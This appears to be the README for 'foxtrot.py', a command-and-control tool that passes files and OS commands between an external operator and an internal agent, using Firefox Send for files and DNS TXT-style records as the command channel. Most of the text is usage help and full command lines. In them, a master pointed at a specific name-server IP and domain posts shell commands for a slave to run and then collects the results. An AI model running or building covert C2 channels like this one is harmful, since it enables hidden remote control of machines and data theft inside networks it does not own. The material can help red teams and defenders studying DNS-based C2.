
Two modes of operation: batch and interactive console

## General help

```
usage: foxtrot.py [--help] --agent [AGENT] --tsigname [TSIGNAME] --tsigrdata
                  [TSIGRDATA] --nserver [NSERVER] --domain [DOMAIN]
                  [--ffservice FFSERVICE] [--verbose {info,debug}] --role
                  {master,slave}
                  <action: send|recv|console|agent> [action options] ...

                
                C&C Infrastructure to deliver files and shuttle command execution instructions 
					 between an external actor and an internal agent, over Firefox Send service,  
                with a command channel over DNS.

                More information https://github.com/dsnezhkov/foxtrot/wiki 
                

positional arguments:
  <action: send|recv|console|agent> [action options]
                        Valid actions: send|recv

optional arguments:
  --help                Foxtrot Help
  --ffservice FFSERVICE
  --verbose {info,debug}
                        Verbosity level. Default: info
  --role {master,slave}
                        Role of the agent.

Required parameters:
  --agent [AGENT]       Agent id
  --tsigname [TSIGNAME]
                        TSIG name and Key
  --tsigrdata [TSIGRDATA]
                        TSIG data file
  --nserver [NSERVER]   Name Server IP
  --domain [DOMAIN]     Domain

<ACTION:  'send'>
usage: foxtrot.py send [-h] --operation {dfile,ocmd,mcmd} [--dfpath [DFPATH]]
                       [--ocmd OCMD] [--ofpath [OFPATH]] [--mcmd MCMD]

optional arguments:
  -h, --help            show this help message and exit
  --operation {dfile,ocmd,mcmd}
                        dfile: send data file for download as data; ocmd: send
                        command instruction for execution be agent, mcmd: send
                        internal command instruction for agent
  --dfpath [DFPATH]     dfpath: Path to readable data file
  --ocmd OCMD           OS command to send
  --ofpath [OFPATH]     ofpath: Path to readable os commands file
  --mcmd MCMD           Internal command to send


<ACTION:  'recv'>
usage: foxtrot.py recv [-h]

optional arguments:
  -h, --help  show this help message and exit


<ACTION:  'console'>
usage: foxtrot.py console [-h]

optional arguments:
  -h, --help  show this help message and exit


<ACTION:  'agent'>
usage: foxtrot.py agent [-h] --operation
                        {generate,delete,reset,ident,show,peek,post}
                        [--interval_low [INTERVAL_LOW]]
                        [--interval_high [INTERVAL_HIGH]]

optional arguments:
  -h, --help            show this help message and exit
  --operation {generate,delete,reset,ident,show,peek,post}
                        generate: generate agent record entry; delete: delete
                        agent record entry; reset: reset agent record entry to
                        defaults; show: show DNS record; peek: peek at job
                        data in the DNS record; post: post request for agent,
                        post response from the agent; ident: identify agent
                        record
  --interval_low [INTERVAL_LOW]
                        Check DNS record every (#)seconds (lower), set to 0 if
                        only once
  --interval_high [INTERVAL_HIGH]
                        Check DNS record every (#)seconds (high), set to 0 if
                        only once
```

## Examples of console
![Console](https://github.com/dsnezhkov/foxtrot/blob/master/docs/console.png)


## Examples of command line operation

```bash
============= Sending Data File==============
Master: Sending data file
foxtrot.py --agent agent_195694e2 --tsigname test2 --tsigrdata config/tsig-test2.dat --nserver 138.68.234.147 --domain s3bucket.stream --role master --verbose info send --operation dfile --dfpath /tmp/datafile2
Slave: Processing request
foxtrot.py --agent agent_195694e2 --tsigname test2 --tsigrdata config/tsig-test2.dat --nserver 138.68.234.147 --domain s3bucket.stream --role slave --verbose info recv
============= Sending OS Execution (file) ==============
Master: Posting os exec() instructions
>>>
test
<<<
foxtrot.py --agent agent_195694e2 --tsigname test2 --tsigrdata config/tsig-test2.dat --nserver 138.68.234.147 --domain s3bucket.stream --role master --verbose info send --operation ocmd --ofpath /tmp/os.cmd2
Slave: Processing request
foxtrot.py --agent agent_195694e2 --tsigname test2 --tsigrdata config/tsig-test2.dat --nserver 138.68.234.147 --domain s3bucket.stream --role slave --verbose info recv
Master: Processing response
foxtrot.py --agent agent_195694e2 --tsigname test2 --tsigrdata config/tsig-test2.dat --nserver 138.68.234.147 --domain s3bucket.stream --role master --verbose info recv
============= Sending OS Execution (command line) ==============
Master: Posting os exec() instructions
foxtrot.py --agent agent_195694e2 --tsigname test2 --tsigrdata config/tsig-test2.dat --nserver 138.68.234.147 --domain s3bucket.stream --role master --verbose info send --operation ocmd --ocmd ps -ef | grep bash
Slave: Showing raw record
foxtrot.py --agent agent_195694e2 --tsigname test2 --tsigrdata config/tsig-test2.dat --nserver 138.68.234.147 --domain s3bucket.stream --role slave --verbose info agent --operation show
Slave: Peeking at request
foxtrot.py --agent agent_195694e2 --tsigname test2 --tsigrdata config/tsig-test2.dat --nserver 138.68.234.147 --domain s3bucket.stream --role slave --verbose info agent --operation peek
Slave: Processing request
foxtrot.py --agent agent_195694e2 --tsigname test2 --tsigrdata config/tsig-test2.dat --nserver 138.68.234.147 --domain s3bucket.stream --role slave --verbose info recv
Master: Processing response
foxtrot.py --agent agent_195694e2 --tsigname test2 --tsigrdata config/tsig-test2.dat --nserver 138.68.234.147 --domain s3bucket.stream --role master --verbose info recv
Master: Peeking at response
foxtrot.py --agent agent_195694e2 --tsigname test2 --tsigrdata config/tsig-test2.dat --nserver 138.68.234.147 --domain s3bucket.stream --role slave --verbose info agent --operation peek
============= Misc ==============
Master: Resetting agent's instructions
foxtrot.py --agent agent_195694e2 --tsigname test2 --tsigrdata config/tsig-test2.dat --nserver 138.68.234.147 --domain s3bucket.stream --role master --verbose info agent --operation reset
Slave: Resetting agent's instructions
foxtrot.py --agent agent_195694e2 --tsigname test2 --tsigrdata config/tsig-test2.dat --nserver 138.68.234.147 --domain s3bucket.stream --role master --verbose info agent --operation reset
Slave: Identifying myself
foxtrot.py --agent agent_195694e2 --tsigname test2 --tsigrdata config/tsig-test2.dat --nserver 138.68.234.147 --domain s3bucket.stream --role master --verbose info agent --operation ident

```